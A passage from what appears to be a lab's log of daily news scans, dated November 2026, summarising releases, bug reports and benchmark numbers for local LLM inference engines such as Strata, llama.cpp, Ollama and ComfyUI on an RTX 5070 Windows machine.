shipped and does **not** carry the accounting fix (`#19632` unmerged, `#19631` closed as duplicate). **Correction to
yesterday's file: `#31934` is closed *unmerged* and master still carries the 3.4x `device_room()` over-count** - read from
`scripts/moe-cache-tune.py` today. Four Windows items carry numbers: a refused page-lock alone costs **60.9 s**
(`#5714`), the 4 KB-page fallback reports **0.00 GiB free** after sleep/resume while **45.7 of 47.7 GB** of shared memory
is held (`#5708`), WMMA **silently masks** the thread scorer at **1747 / 3048 / 3174 tok/s** (`#5693`), and **`#5715` is
our own box** - RTX 5070, 64 GB, Windows 11 26H2 - where Qwen3.6 starts only at 32K near **20 tok/s** against ~60 on
llama.cpp. **`#5328` was closed by its own reporter**: 0.1.59 is **not** slower than 0.1.56 (chat 93.4 &rarr; 95.0, 16K
prefill 3419 &rarr; 3697), which withdraws one of three reports behind the gated engine control. ComfyUI `#17656` shows
the split a sum hides (**dedicated 12.2 &rarr; 9.95 GB**, shared 0.46 &rarr; 2.69, sum unchanged) and a **5x** slower
sampling step in **1 run of 8**. Colibri fixed two **silent-fallback** bugs in `dev` twenty minutes before this scan
closed. arXiv advanced to **Tuesday 10 November** (127 + 80 + 157 cs.CL; 295 + 214 + 517 cs.LG) and **Ostinato** states
llama.cpp's 32-token cache cliff as its motivation while sending **84 %** of a short prefill's routes to a resident set.
HN's budgeted MoE engine loses **9 %** under +8 GiB of external load where a configured one loses **27 %**. Zero YouTube
uploads in-window; the mined 2026-10-26 video names **RTX 5070 at 49.7 vs 15.7 tok/s**. Reddit **403** with a 1,522-byte
body, fifteenth failure in sixteen days. No engine started, `ai_bench` untouched, WSL shut down and verified.

**2026-11-09 &middot; [Daily news scan: Strata ships 0.2.13 and deletes eight env switches, llama.cpp's deterministic Top-K lands exactly on b12208, and `ollama ps` under-reports VRAM by 4x](NEWS-2026-11-09.md)**
&ndash; a **24.0 h** window (2026-11-08T14:30Z &rarr; 2026-11-09T14:30Z), the scheduled 06:30 run, after a clean exit and
`verify OK` the day before. **Strata `v0.2.13` / engine and Control `0.1.59`** published 2026-11-09T12:46:51Z (feed
sequence 123, Windows CUDA 13 engine **630,783,433 B**, sm_75/86/89/120, min driver 580.65) and it is mostly a
*defaults* release: **six launcher-written settings are now the engine's own defaults**, **eight opt-in switches were
deleted** (`STRATA_DF2_GATE`, `_MMVQ_PF`, `_GR_Q32_PL` and five more), and the **fit label stopped counting the lookup
table** - the 28.8 GB shard - so a "fits" from 0.2.13 is not comparable with one from 0.2.12. Its DFlash2 per-card
defaults (window 6&rarr;8, confidence 0.35&rarr;0.55) apply to **cc 12.0 cards with 48 GB or more**, so **not ours**, and
the vendor ran tool chats on an **RTX 5070** while recording a **398-406 s first launch on that card with the cause
unknown**. **`#5327` closed** with the cleanest A/B on our quant family from another reporter: `q2_0` decoded **116.7 /
119.9 tok/s on 0.1.54 against 45.7 / 54.3 on 0.1.57** at 1M context, and the fix is on the **Linux file-cache/hugetlb
path**, so the Windows exposure is unestablished rather than fixed. **`#5289` survived 0.1.58 (8/8)** and its reporter
**retracted two comments as hallucinated** - a maintainer reply and a fix that never existed. **llama.cpp `#31084`
merged at 2026-11-08T14:42:58Z and tag `b12208` *is* that commit** (compare: identical): mean KLD **0.0011 ->
0.000000**, same-top-p **99.48 -> 100.000 %**, **geomean 0.89 of master's time**; with CCCL 3.4.3+ one or two rows still
use `DeviceTopK`, so a determinism row now names its build. `#31927` moves MTP's target hidden states to a device buffer
(**4-10 % prefill**), `#31419` stops uploading unread inputs (bit-identical), and **`#31709` releases Windows working-set
pages (22.75 -> 0.51 GB full offload)** - but its own limit says **heavy expert offload sees no reduction**, which is our
config. **`#31934` found a 3.4x under-report in `scripts/moe-cache-tune.py`** whenever a draft model loads (**1,691 vs
5,696 MiB**), the tool behind last scan's top experiment. **`ollama ps` reported 2.50 GB against `nvidia-smi`'s 10,966 +
11,748 MiB** and printed "100 % GPU" for a split model - the readout two of our own notes used as evidence. ComfyUI
`#17634` states in its own body that **"precision follows memory pressure, so changing available VRAM can change
generated output"**. arXiv **advanced to Monday 9 November** (41 new cs.CL, 121 new cs.LG) after three frozen days;
BitDecoding-FP4 puts the FP4-KV accuracy loss in the **query** (logit error 60 % -> 1 %). HN's 446-point
**llama-modchip** claims 284B at 56.56 GiB / 1.71 bpw, and its thread contradicts its own baseline arithmetic while
supplying the one transferable mechanism: non-temporal MoE streaming so cold experts stop evicting hot KV from L3.
**Zero YouTube uploads in-window** (`ytsearchdate` does not exist in this `yt-dlp`; 10 of 30 candidates date-checked).
Reddit **403 with a zero-byte body** for the fourteenth day in fifteen. No engine started, `ai_bench` untouched, WSL shut
down and verified.

**2026-11-08 &middot; [Daily news scan: the cache-share lever we could never build finally merges, our own reference pack was silently re-converted, and a Q2_0 native pack still hard-crashes the newest engine](NEWS-2026-11-08.md)**
&ndash; a **24.0 h** window (2026-11-07T14:30Z &rarr; 2026-11-08T14:30Z), the scheduled 06:30 run, after a clean exit and
`verify OK` the day before. **llama.cpp merged `#30966` at 2026-11-07T16:20:59Z** (+1169/-183, 18 files) - the
`--moe-cache-cpu-share` lever recorded as blocked since 2026-10-24 - and it ships
**`scripts/moe-cache-tune.py`**, which runs six (cache x share) cells and prints the machine's own curve: **24.2 -> 47.6
tok/s at a 6,464 MiB cache and 65.5 -> 54.1 at 19,392**, so the share's sign depends on cache size, measured rather than
argued. The safe build name is now **`>= b12202`**, not b12189. Two merges beside it reprice knobs we hold: `#31888`
(Gemma 4 CPU no longer waits on cached experts, **+7-9 % TG**, "logits were identical", and share 0.95 at a 4x cache goes
**86.9 -> 93.2**) and `#31854`, which switches the CPU backend's F16 matmul to **F32 `src1`** - a numerics change on the
`--cpu-moe` path we run. **Our reference pack was re-converted in-window and the source model changed with it**:
`ggml-org/Qwen3.6-35B-A3B-GGUF` `7878dc9a90 -> eb0b3cc97f`, `.src_sha` `995ad96e -> 345d467b`, Q4_K_M **19,473 -> 19,591
MiB (+118)**, total 126.97 GiB at the same 14 files - so our staged `baec3ebe` copy is **two conversions old** and a fresh
download is different bytes under the same name. **`#5289` reproduced 8/8 on engine 0.1.58**: a **Q2_0 native pack under
`STRATA_KVA=1`** SIGSEGVs on the first long prefill (`Prefill::run_impl`, offset `+0x34caa7`), clean with KVA off
(prefill 952.8, decode 49.9) and clean on IQ3_XXS with KVA on - **our pack family, so it is a hard stop, not a note**.
`#5570` then names a switch we never declared - the Qwen engine's **`--prefill-borrow` / `--no-prefill-borrow`**
(`generate.cpp:835-837`, priced in three docs files) - and decomposes a 16 GB card to show a **2.03 GB `scratch` region
the engine's own layers line omits**, printed only behind an env var, while the engine reported 16.71 GB in use and
`nvidia-smi` 15,489 MiB. Ollama's VRAM accounting is being fixed in public (`#19609` fixes the 4-8x hybrid KV
over-prediction, `#19393` stops billing CPU-resident input tensors, `#18978` corrects our own 2026-10-11 attribution of
`shared object initialization failed` to **lazy module loading under memory pressure**, `CUDA_MODULE_LOADING=EAGER` 6/6
against 8/8 crashes). ComfyUI's `int8_convrot` unload leaks **+9.3 GiB VRAM and +20.1 GiB RAM** past `POST /free`, plus
three `aimdo.dll` access violations on **RTX 50-series**. **arXiv did not advance** (second day); three frozen-batch
papers were read, and the keeper says **English-calibrated expert pruning costs 1.7 points of English and 21.4 of
Lithuanian at 25 %** - our learned `.strp` expert profile is a task-specific instrument we have never tested. Reddit
403 for the thirteenth day in fourteen. No engine started, `ai_bench` untouched, WSL shut down and verified.

**2026-11-07 &middot; [Daily news scan: Strata ships 0.2.12 with a file-tier accounting fix on the 12 GB path, llama.cpp's pinned buffer turns out to be reallocated 33 times per batch on our exact card, and a third engine runs the 510 GB model by gating 2-bit words on the model's own confidence](NEWS-2026-11-07.md)**
&ndash; a **24.0 h** window (2026-11-06T14:30Z &rarr; 2026-11-07T14:30Z), the scheduled 06:30 run, after a clean exit and
`verify OK` the day before. **Strata published `v0.2.12` / engine `0.1.58`** (2026-11-07T08:54:40Z, tag commit
`146df3c`, 42 assets), and its 12 GB section is three testable statements: prompts on UD-IQ4_XS-v31 read **87 -> 264
tok/s at 2K and 361 -> 981 at 32K** on a 3060; **the second start-up check no longer counts the engine's own memory as
free**, which is what was pushing 12 GB cards onto the slower file cache (**3 of 3 starts on 0.2.11, 0 of 3 on 0.2.12**,
`STRATA_FILE_TIER_HONEST=0` to revert); and a tuned DFlash2 drafter becomes Auto **for that quant only** - not for our
`q2_0`. The declarations that bound it: speeds were **not re-measured on the final packages**, and reporting changed so
a short request now reads **125 instead of 215 tok/s** because admission time is counted. **llama.cpp reallocates an
~80 MiB pinned host buffer every time a request finishes, and both the report and the fix are on an RTX 5070 12 GiB
SM120**: `#31840` counts **33 `cudaMallocHost` calls in 1.043 s** and **32 `sched_reserve` calls totalling 1.434 s**
over stretches with no GPU work; `#31841` keeps the scheduler and reads **70.554 s -> 59.157 s (-16.15 %)** with
`cudaMallocHost 33 -> 0`. That is the sixth item for the WDDM note and the first with our card's number: the pinned pool
is not only **capped**, it is **churned**. Strata's own new bug is the accounting failure our gate exists for -
`#5496`: 0.2.11's prompt-path pick reads free VRAM **before** the expert arena allocates it, over-estimates by
**5.4-6.3 GiB per card**, and stops at `pool 3 has 271 slots, a window needs 320` - plus three reports on our OS or
engine line (**Windows GPU loss with WHEA-17 at build 26300**; **0.1.57 slower than 0.1.56 on sm_89 Windows** with the
**32768-token chunk on CC 8.0+** named as the mechanism, which includes our CC 12.0; and **decode halving while power
drops 100 W** at a 99 % cache hit). A third engine, **PROMETHEVS**, runs the full 510 GB DeepSeek-V4.1 on 64 GB + one
12 GB card by gating a **2-bit copy** on the model's own top-2 confidence and correcting at exact FP4 -
**98.3 % agreement against 97.4 % uncorrected, at 5.8-7.4 tok/s against 2.14 exact** - and its hardware check
**refuses our compute capability**. The shipped pack moved revision with **every size identical** (README-only, and the
README now names **Strata** as a runner). **arXiv did not advance** (Saturday; the export API lags the listing by a
batch day), but its `StrataFlux` paper prices our `q2_0` regime: **2-bit weights and KV recover AIME 11.0 % -> 47.1 %
at unchanged GPU memory**. No engine started, `ai_bench` untouched, WSL shut down and verified.

**2026-11-06 &middot; [Daily news scan: llama.cpp merges the third expert-cache policy in three weeks, the CPU-share lever gets a machine-calibration script that prices it on our card class, and ComfyUI's Windows pinned pool turns out to be 40 % of RAM](NEWS-2026-11-06.md)**
&ndash; a **24.0 h** window (2026-11-05T14:30Z &rarr; 2026-11-06T14:30Z), the scheduled 06:30 run, after a clean exit and
`verify OK` the day before. **llama.cpp merged `#31233` ClassLRU** (commit `c4fb579`), the third expert-cache
replacement policy in three weeks: eight LRFU/MQ classes on a decaying score, **+6 %/+7 % decode versus SLRU**, and - the
part that binds us - it **loses at 1.0-1.1x of single-token capacity**, which is exactly where our 512 MiB rung
(**0.95 tokens' worth**) sits. The engine now prints **`N slots (P %, T tokens worth)`** and splits the hit rate by
ubatch (**42.49 % at `ubatch <= 8` against 0.86 % above it**), so a rung can be declared in a unit that transfers.
**`#30966` is still open but now ships `scripts/moe-cache-tune.py`**, which prints the machine's own constants and a
(cache x share) grid; the closest published row is an **11 GiB card on Qwen3.6-35B-A3B**: **42.11 tok/s with no cache,
23.5 at a small cache, 64.5 at 6,784 MiB with share 0.95** - so a cache below ~1 token's worth is a large loss, and the
share's **sign depends on the cache size**. **Strata `#5391`** measures the resident-versus-mmap reversal (mmap 11.5 vs
tier 20.2 at 46 GiB, a **12x** re-read factor; the tier **loses 6 %** at 512K and wins at 1M) and reports **~20 % lower
recall decode on 0.1.57 on the disk path**, which narrows 0.2.11's +102 % share row to a GPU-side mechanism. **ComfyUI
`#17578`** names the Windows pinned pool as **`ram * 0.40`** and shows desktop stutter at **52 % VRAM**, gone with
`--disable-pinned-memory` at **+41 % wall** while streaming and **free when resident**. Also: **Ollama `v0.40.15`**
adds a second decision-model family that is **Apple-silicon-only**; **ComfyUI `v0.44.1`** ships a release with no notes
and the two **nine-day-404 releases now resolve back-dated**; and **arXiv advanced to 2026-11-06** (94 cs.CL, 224 cs.LG)
with two papers that price instruments we hold. No engine started, `ai_bench` untouched, WSL shut down and verified.

**2026-11-05 &middot; [Daily news scan: Strata ships 0.2.11 and 0.1.57 with a +102 % decode lever on exactly our shape, the vendor states that agent prompts are non-deterministic under any chunk change, and a third engine reproduces the half-size expert cache](NEWS-2026-11-05.md)**
&ndash; a **24.0 h** window (2026-11-04T14:30Z &rarr; 2026-11-05T14:30Z), the scheduled 06:30 run, after a clean exit and
`verify OK` the day before. **Strata published `v0.2.11`** (2026-11-05T12:49:59Z, 40 assets, Control and every engine
**0.1.57**, feed sequence 121) **two hours before the scan**, so the bump target moves again to **app 0.2.11 / engine
0.1.57 / Control 0.1.57**; the Windows CUDA 13 engine still names **sm_120** with build id `0bdcef4682c5+cuda13.0`, while
the body's `975eaab2bb40` is the manifest id. **The number that reaches this box is not the headline feature: the
CPU/upload share for missed experts now follows the CPU's measured speed (ceiling 0.95, was 0.60), and the vendor's own
12 GB row is "one card, 12 GB, 2 CPU workers: 31.1 &rarr; 62.7 tok/s (+102 %)"**, with 4 workers **58.3 &rarr; 79.1
(+40 %)** and 32 workers flat &ndash; the shape our own 8/16/24-thread ladder found. **The `--prefill auto` ceiling moves
8192 &rarr; 32768 on sm_80+**, but the release itself says a 12 GB card picks **4,608** tokens by itself and that on the
**RTX 5070 the chunk was 7,936 whatever the ceiling**, so last scan's #5199 warning cannot fire here through the default.
**The vendor now states that attack block selection sits on near-ties under 1e-3 on 75-93 % of queries, so any chunk
change flips blocks on 70-90 % of queries** &ndash; an O(1) KL on agent prompts against ~1e-5 on plain text &ndash; and
says its own agent-prompt KL figures (route-tail skip **0.203**, K-quant **0.065/0.052**) "may be inflated by this effect
and were not re-measured". **`#5059` closed, and the fix is the symptom**: the app no longer declares a false start
failure, but nothing says the app restores a resident budget, so `resident_budget_gib` stays explicit. **#5115 and #5199
are still open and mentioned nowhere in 0.1.57**, so the 0.1.54-versus-0.1.56 control stands and gains a third arm.
**`#5213` gained a second vendor**: an RX 7900 XTX 24 GB picking `--draft-conf` **0.7** where its 10,712 slots prescribe
0.5, worth **85.3 &rarr; 94.5 tok/s (+11 %)**. **An independent 100 GB MoE (`ik_llama.cpp` #2849) says more cache is not
better** &ndash; 20 GB 38.7, 25 GB 37.6, 30 GB **34.5 tok/s**, because decode tracks **host bytes per token** &ndash; and
that **mlocking 106 GB changed nothing (32.1 vs 32.6 tok/s)**, which bounds what our WDDM note can promise. **A third
engine (`QEngine` #8) reproduces Qwen3.8-Flash-Next decoding on half its expert cache after multi-conversation work**
(166.8 &rarr; 134.0, &minus;20 %, slots 3,766 of 9,070) **and names the covariate our ladders never recorded**: how many
conversations the process served earlier. **arXiv advanced one batch day and its best paper is an instrument we lack**
(2611.06397: non-prefix KV reuse loses **19-100 %** of context-dependent answers), and **Hugging Face's in-window movement
is the pack 0.2.11 now ships** &ndash; `unsloth/Qwen3.8-Flash-Next-GGUF` `d9620119` at 2026-11-04T17:43:43Z, whose
per-set totals verify the release's download table and whose UD-Q2_0 (**70.55 GB**) is **not** our staged `q2_0` pack
(~66.4 GB). **Seven shortlist items, cheapest first, three of them edits**; the first is putting the near-tie mechanism
into the determinism section. No engine started, `ai_bench` untouched, WSL shut down and verified.

**2026-11-04 &middot; [Daily news scan: Strata ships 0.2.10 and makes DFlash2 the default drafter on our architecture, two independent reports put engine 0.1.56 slower than 0.1.54, and llama.cpp's held multi-seq KV PR has merged into v0.9.0](NEWS-2026-11-04.md)**
&ndash; a **48.0 h** window (2026-11-02T14:30Z &rarr; 2026-11-04T14:30Z), twice the usual width because **the log carries
no entry of any kind for 2026-11-03** &ndash; the previous line is `[Mon 11/02 6:38:51] daily news scan exit 0` and the
next is this run's start, so the wrapper did not run that morning. **Strata shipped `v0.2.10`** (2026-11-02T23:52:47Z, 40
assets, Control and every engine **0.1.56**) 9.4 h after the last scan closed, and **the bump target moves to app 0.2.10 /
engine 0.1.56 / Control 0.1.56**. What reaches this box is the drafter: **DFlash2 becomes the default for Qwen3.8 on CUDA
architectures 8.6, 8.9, 12.0 and 12.1** &ndash; ours is 12.0 &ndash; at **625 MiB** against the **5.2 GB MTP layer** it
replaces, worth **+7.88 % greedy / +6.23 % short sampled / +1.38 % long** on the release's one sm_120 row. **Against that,
the window carries the first two independent reports that 0.1.56 is *slower* than 0.1.54, naming two different
mechanisms**: **#5115**, four mirrored arms with fresh engines 30 s apart on an **RTX 5080 16 GB / Windows 11 / sm_120**,
reads decode **114.1 &rarr; 85.5 tok/s (&minus;25.1 %)** with **expert slots unchanged (3083/3185 vs 3104/3062)** and
non-overlapping ranges &ndash; so not a cache-size effect; **#5199** shows the other mechanism in the log, because
**0.1.56 defaults the prompt chunk to 16384** and the prompt path lends VRAM out of the expert slots, taking on-card
experts **572 &rarr; 258** and decode **&minus;12-18 %**, while `--prefill-chunk 8192` restores **707** slots &ndash; with
**arm 5 as its control: 0.1.55 given 16384 by hand also falls to 240**. **#5059 is the bump prerequisite**: on a **64 GB
Windows** box the **0.2.10 app stops sending `--resident-budget-gib`**, so the engine takes the `mmap` path and a **~43 GiB
page-locked copy** the app never accepts as started, while the same **0.1.56 engine under the 0.2.9 app works**. **llama.cpp
published `v0.9.0`** (2026-11-04T13:08:06Z) &ndash; the first versioned release since v0.8.0 &ndash; carrying **#29510
merged 2026-11-02T16:13:34Z** (49 files, +1205/&minus;331): the `flash_attn_ext_rows` op that restores multi-seq prefill,
**2982 &rarr; 8626 tok/s on Gemma-26B** and **1106 &rarr; 2778 on Qwen3.8-27B** at N_KV 400000. That PR is the one we held on
2026-11-01a for a shared-prefix bug, and **I checked the released tree: the `TAG_KV_ROWS_SIMPLE_SPLIT` disable guard its
maintainer proposed on 2026-11-02 is absent from `v0.9.0`, and `init_batch` still enters "first try simple split"** &ndash;
so the release runs the path rather than routing around it, and the hold is **lifted but not verified by a test**.
**#4402 closed 2026-11-04T08:46:40Z as solved while the 16 GB class it could not explain was never re-run**, and its
reporter supplied the closing objection plus the log line that belongs in every speculative row: **draft acceptance
saturates to 98.9-99.3 % minutes before a repetition collapse**, against 65-85 % on healthy turns. **Hugging Face**: five of
six tracked packs unmoved; the **Coder pack moved revision again** (`0b1d5da5` &rarr; `54229d38`) and is **still not a
coherent 6-shard set** &ndash; shard 1 is **5.78 MB**, shard 6 is **absent** &ndash; while **shards 2-5 sum to exactly the
72.1 GB** 0.2.10 publishes for its built-in `--model ISTA-DAS-Coder`, so the app pins a subset and a hand-built download is
still broken. **arXiv advanced two batch days** (63 cs.CL + 37 dated 11-03/11-02; 100 cs.LG all 11-03), and **Bevy
(2611.04794) argues against one of our own shortlisted levers**: *"prefetching can be harmful when there is an expert cache
in GPU memory... proper request scheduling beats prefetching"* &ndash; which is #4978's prefetch-only design. **[YT]** one
in-window upload (Local Explained, 2026-11-03, `j9eFE-apHdw`, 1,934 s) reproduces our thread ladder from the other side
(**12 threads &rarr; 6 took 20-21 to 24.4 tok/s because 65 % of CPU time was spinning**; our no-SMT box prefers **16 over
24**, so the rule is about SMT) and prices the decode/prefill RAM split (**24 GB answers at 22 tok/s, 20 GB at 9, 12 GB at
4.5; prefill 115 &rarr; 34 &rarr; 15 &rarr; 40 GB recovers**). **[RD] 403 on both endpoints &ndash; ninth failure in ten
days, sixth consecutive**; **[HN]** 2,386 stories, two leads, nothing on axis. Three engines in one window (Strata,
llama.cpp, Colibri) independently moved a drafter default and a host-memory allocation, which is why the shortlist's first
three items are declaration edits rather than experiments.

**2026-11-02 &middot; [Daily news scan: the 0.1.54/0.1.55 decode regression is retracted by its own reporter, a seven-engine sweep finds no version difference on our card family, and the routing prior is a 2.3x cache-hit lever the 0.2.9 default removed silently](NEWS-2026-11-02.md)**
&ndash; a **23.4 h** window (2026-11-01T15:07Z &rarr; 2026-11-02T14:30Z) from the scheduled 06:30 run. **Strata #4826 is
closed 2026-11-02T12:42:17Z by the reporter who filed it**, and the correction is his own: *"due to strata's caching of
experts, a second sequential run of mtp-bench.py shows much better performance than the first run, and fully explains the
performance regression I had observed and **wrongly attributed to different engine versions**"* &ndash; so the only **RTX
5070** witness for the **&minus;22.7 %** that `NEWS-2026-11-01` headlined is a **warm-up artifact**, the family's third
self-correction after #4778 and #4410. **A second negative lands the same day (#4996)**: RTX 5070 12 GB + 5060 Ti 16 GB
on **Windows 11 / CUDA 13**, NVFP4 at 262,144, `--kv q4_0`, `--spec 16`, `--vram-reserve-mib 0`, layer split K=27 - **seven
engines 0.1.47 &rarr; 0.1.55 read decode 66.6-70.0 tok/s with a 3.6-7.9 tok/s spread inside each engine's own runs**, and
its author's own verdict is *"not statistically meaningful"*. **#5000 supplies the day's real mechanism**: same engine, only
`STRATA_ROUTE_PRIOR` changing, on an 8 GB card - decode **28.0 vs 22.6 tok/s** and expert-cache hit **60.8 % vs 27.0 %**,
**24/24 passing in both**; after the update **0.1.52 prior 1.5 = 24.2 t/s at 45.9 % hit** against **0.1.55 prior 0 = 16.3
t/s at 20.9 %** (**&minus;33 %**), and *"0.1.55 prints nothing about routing when the prior is off, so our `strata update`
changed which experts run, and our speed, without a line in the log"* &ndash; the hit-rate mechanism behind the **+22.9 %
perplexity** we measure, with a pass rate too coarse to see it. **#4994** names the bump's Windows prerequisite: on a
**working 0.1.54** at 45-78 tok/s, `strata.py update` (feed 118) fails **Control 0.1.55 with `0xC0000135`** and the engine
test-start because `default_test_start` **strips `lib_dirs`** and loses `cublas64_13.dll` &ndash; while **#4996 documents
the safe path**, rewriting **`engine.pinned`** in `components/.updates/state.json`, which `serve/server.py` re-resolves at
every start. **llama.cpp #30698**: **MTP plus `--mmproj` aborts at startup** on every build after **#30257 (`781dbc5ac`)**,
with three reporters and a working patch &ndash; and our Qwen3.6 pack ships `mtp-*` beside `mmproj-*`. **Two
memory-accounting facts on our gate**: **Colibri #2156** merged a fix treating `ullAvailPageFile=0` as unknown (*"can
advertise a large runnable memory budget even though Windows cannot commit another byte"*), and **Ollama #19463** has
`PredictServerVRAM` over-counting hybrid KV **4-8x** and always billing f16, evicting a `keep_alive=-1` runner at
**predicted 24.9 GiB against 22.5 GiB available** while the log showed **8,704 MiB** of KV. **Image track**: ComfyUI's
**dynamic VRAM was silently disabling native FP8 on sm_120** &ndash; **1.07 vs 1.72 it/s** on Flux dev, RTX 5070 Ti,
interleaved &ndash; fixed the same morning by **#16941**. **Zero releases** anywhere; **arXiv advanced** for the first time
since 10-30 (**86 cs.CL + 198 cs.LG**) and gave **TraceSpec** (*"aggregate acceptance can rise with context length while
declining within matched late browsing actions"*), the formal form of our own MTP aggregate; the **Coder pack we pin was
re-published mid-window and is currently incomplete** (shard 1 is 6 MB, shard 6 absent); **Reddit 403 an eighth time in
nine days**, **HN 1,892 stories with nothing on axis**, and one in-window **YouTube** upload (SkildCore, 324 s) whose
**10 %-of-expert-size** rule our ladder contradicts at 24-31 %.

**2026-11-01 &middot; [The resident budget above 8 GiB: +11.4 prefill tok/s per GiB to 8, about +20 above it, no ceiling at 16, and decode moves too](RESIDENT-ABOVE-8-2026-11-01.md)**
&ndash; **28 arms in two runs**, engine **0.1.47**, `q2_0` pack, `--prefill 2048 --reserve 900 --cache 1500`, a
**19,769-token** prompt, one process per arm. First run, rungs 2-16: prefill **578.0** (2 GiB, n=5), **600.4** (4),
**622.6** (6), **646.5** (8, n=7), **683.2** (10), **692.8** (12), **733.1** (14), **779.2** (16) tok/s, with
`granted == declared` and `resident_pinned: true` at every rung and **2 &rarr; 8 fitting +11.39 tok/s per GiB at
R&sup2; = 1.000** (reproducing the 10-31 file's +11.2 on another night). Second run, **n=5 per rung at 8/12/16**: **659.1
/ 727.3 / 815.6 tok/s**, so **8 &rarr; 16 is +19.6 per GiB and +23.8 %** (Welch t = 26.9) and the single-run slope
supersedes the pooled +15.8 &ndash; the old 8 GiB top rung was a commit limit, not an optimum, and **a prefill number now
carries its `resident=` or it is not comparable**. **Decode moves too**: 68.4 &rarr; 80.1 tok/s from 8 to 16 GiB
(+11.7, t = 2.58) with a **28 % spread inside one rung**, which corrects this file's own first reading that decode does
not travel &ndash; it is variance, not a day offset. Nothing clamps at 16, so **#4860's ~23 GiB per-allocation ceiling
stays untested**: 24 GiB needs **42.35 GiB** free commit against a 36.65 GiB peak, making **17.0 GiB** the reachable
rung. The **lend region is 0 of 790 in RAM at every rung** (*"0.00 GiB of the budget's remaining"* after 24,576 ranked
pairs), and the engine's two suggested fixes are both closed: `--prefill 1024` lends 498 slots with still 0 in RAM at
**-23.4 %** prefill, and `--prefill 4096` is clamped to 2048; covering ranked plus lend needs ~32.8 GiB resident, which
the gate prices at **51.1 GiB** free commit, 14.5 GiB beyond the box.

**2026-11-01, second run &middot; [Daily news scan: a prefill knob that cannot fire under `--parallel`, KVA hard-disabled in exactly the mode serving uses, and llama.cpp's multi-seq KV PR still breaks shared prompts](NEWS-2026-11-01a.md)**
&ndash; a **0.5 h** window (2026-11-01T14:36Z &rarr; 15:07Z), run early on request; the 06:30 task had already closed at
**14:35:16Z**, so this file is additive and re-covers nothing. **Strata #4929**: `STRATA_PREFILL_HELPER_SOURCE` is gated
on `o.batch <= 0`, so it **never engages with `--parallel N`** and halves prompt TTFT when it does &ndash; a four-card box
paying **~7.4 s to first token regardless of prompt length** while decode holds **55-60 tok/s at a 100 % cache hit rate**,
because the prompt path borrows 1,277 cache slots and **0 of their experts** are in RAM, so the planner prices
**271.2 GB of drive reads per 32 K prompt**. **Strata #4927/#4930**: `STRATA_KVA=1` is blocked by `o.batch > 0`, i.e.
off in the mode serving uses; a fork patch on one **RTX 5090 Laptop 24 GB** takes **70K/190K TTFT 22.5 s -> 19.1 s** with
**solo and batch tokens identical** and engine-0.1.55 app gates PASS, but the concurrent short request goes
**18.35 s -> 37.1 s** &ndash; and it **approximates 32,768 of 38,914 positions**, which is why any KVA arm here carries the
92/93-letter metric. **llama.cpp #29510** still *"breaks shared prompts"* per its author and the maintainer concedes
`llama_kv_cells` may need reworking: **`-kvu` for multi-seq is on hold**. **Two declines with vendor-authored reasons**:
**#4856** `STRATA_SPEC_PCUM` (**+1.5 % HIP sampling, 4-6 % slower at 33 K/110 K**, *"the gain is small or negative"*) and
**#31079** (NVFP4's high scale byte reads past a 128-entry LUT on Vulkan; the author's survey leaves **Blackwell native
undefined**). **Nothing shipped**: Strata still **v0.2.9**, llama.cpp still **b12032** with master's head at 06:46:43Z,
**0** Strata commits, **0** Ollama updates, and **#4860 - this morning's WDDM headline - did not move**, so our
**~31.7 GiB** figure is still uncorrected. **3** GGUF repos in 31 minutes (~5.8/h, matching yesterday's ~5.9/h), **arXiv
frozen a fourth day**, **Reddit 403 a seventh time**. One correction to this morning's own file: its header's *"14:30Z and
16:10Z"* read interval is impossible, since the run exited at **14:36:27Z**.

**2026-11-01 &middot; [Daily news scan: the WDDM "50 % of RAM" ceiling is a per-allocation limit and not a pool rule, three cards report a 0.1.54/0.1.55 decode regression, and llama.cpp states batch invariance as a kernel contract](NEWS-2026-11-01.md)**
&ndash; a **24.0 h** window (2026-10-31T14:30Z &rarr; 14:30Z today). **Strata #4860 (2026-10-31T22:31:46Z, unmerged, with
its own measurements on a 64 GiB Windows box) refutes the folk rule this lab has quoted since 2026-10-22**: one
`cudaHostAlloc`/`cudaHostRegister` **succeeds at 23 GiB and fails at 24 GiB with 58 GiB of RAM free**, while
**cumulative 1 GiB pins reach 45.0 GiB** (46.0 fails) - exactly the `IDXGIAdapter3` **NON_LOCAL budget of 47,268 MiB** -
so *"the folklore '50 % of RAM' is this per-allocation ceiling, not a pool rule"*. Our note's **~31.7 GiB `[INFERENCE]`**
(`WDDM-SHARED-SEGMENT-2026-10-22.md`) is therefore the right order **for one allocation** and **~14 GiB too low as a pool**,
the failure at the limit is **silent** (`page-locking refused (out of memory); trying pageable memory`), and the same PR
prices the pin modes at **6.25 against 4.29 GB/s** H2D with **4/4 byte-identical** output. **Three cards now report
0.1.54/0.1.55 decode far slower than 0.1.52** &ndash; **#4826** on an **RTX 5070**, our card (**17.49 s -> 21.46 s,
&minus;22.7 %** on the same model and flags), **#4841** on a 3090 (**80 -> 60 tok/s**), and a commenter on a 3070 8 GB
(**30 -> 8-10 tok/s**) for whom `STRATA_ROUTE_PRIOR=1.5` **does not help**; the candidate mechanism our own instrument has
already priced is that **`--kv-resident 32768` stopped being a default** (*"enabled by default in 0.1.52, and 0.1.53; now a
flag"*) &ndash; **q1** measured that flag at **7.2 -> 69.1/83.0 tok/s**. No maintainer has answered, so this is enough to
**change the bump's declaration** and not enough to name a version as slower. **llama.cpp #31504 writes batch invariance
down as a kernel contract** (*"a kernel scoring M>1 rows at once must be bitwise identical to the serial result"*), names
**batched requests, prefix-cache hit-vs-miss and speculative verify** as the places it was violated, verifies **ub1 vs
ub512 bitwise-identical logits over 140 positions at twelve ub values** and **MTP 2-row verify delta +0.25 -> 0.0**, and
declares its remainder (**past position 196 in 4 of 8 prompts**). **Strata #4879** shows a **local `sm_120` build on nvcc
13.2 scoring 0/10 on a tool-call probe where the prebuilt 1.55 scored 10/10 on the same host**, with short factual smokes
passing throughout and a second reporter on nvcc 13.4.92 clean. **Ollama #19432 merged** (2026-10-31T22:46Z): `/v1` was
injecting `temperature 1.0`/`top_p 1.0` and resetting penalties, so **qwen3.6's `presence_penalty 1.5` became 0** &ndash;
Strata **#2940**'s class in a second engine. **One in-window video (`Kai`, 2026-10-31) was read from captions**: the fork
**Avalon** does **not run on Windows**, and its transferable mechanism is a draft head with a **65,000-token vocabulary
sharing the target's expert cache** plus a **400 MB** reserve. **Hugging Face**: **>=100** GGUF repos created in seventeen
hours, `mudler/Kolibri-1-APEX-GGUF` **moved revision again with identical sizes**, no first-party publication for the third
